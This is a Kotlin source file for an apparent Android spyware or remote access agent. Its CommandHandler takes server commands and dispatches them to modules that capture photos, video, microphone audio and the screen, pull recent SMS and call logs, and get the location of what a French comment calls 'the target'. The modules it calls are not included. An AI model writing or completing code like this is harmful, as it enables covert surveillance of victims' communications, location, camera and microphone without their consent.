package com.remotecontrol.agent.core

import android.content.Context
import android.util.Log
import org.json.JSONObject

/**
 * Reçoit les commandes du serveur et les délègue aux modules concernés
 * (caméra, micro, SMS, appels, position).
 */
class CommandHandler(private val context: Context) {

    companion object {
        private const val TAG = "CommandHandler"
    }

    fun handle(command: String, args: JSONObject) {
        Log.d(TAG, "Commande reçue : $command")
        when (command) {
            // ── Caméra & Micro ──
            "capture_photo" -> CameraManager(context).capturePhoto()
            "start_video" -> CameraManager(context).startVideo(args.optInt("duration", 10))
            "start_audio" -> AudioRecorder(context).start(args.optInt("duration", 10))
            "stop_media" -> {
                CameraManager(context).stopCapture()
                AudioRecorder(context).stop()
            }

            // ── Messages ──
            "fetch_sms" -> SmsManager(context).fetchRecent()

            // ── Appels ──
            "fetch_calls" -> CallManager(context).fetchRecent()

            // ── Position ──
            "get_location" -> LocationManager(context).getCurrentLocation()

            // ── Capture d'écran ──
            "start_screen" -> {
                // Demande la permission MediaProjection à la cible
                ScreenPermissionActivity.requestPermission(context) { resultCode, data ->
                    ScreenCaptureManager(context).start(resultCode, data)
                }
            }
            "stop_screen" -> {
                // Arrêt de la capture (géré par le singleton si besoin)
                Log.d(TAG, "Arrêt capture d'écran demandé")
            }

            // ── Infos appareil ──
            "get_info" -> sendDeviceInfo()

            else -> Log.w(TAG, "Commande inconnue : $command")
        }
    }

    private fun sendDeviceInfo() {
        // Le register a déjà envoyé les infos ; on peut renvoyer un ping ici
        Log.d(TAG, "get_info demandé")
    }
}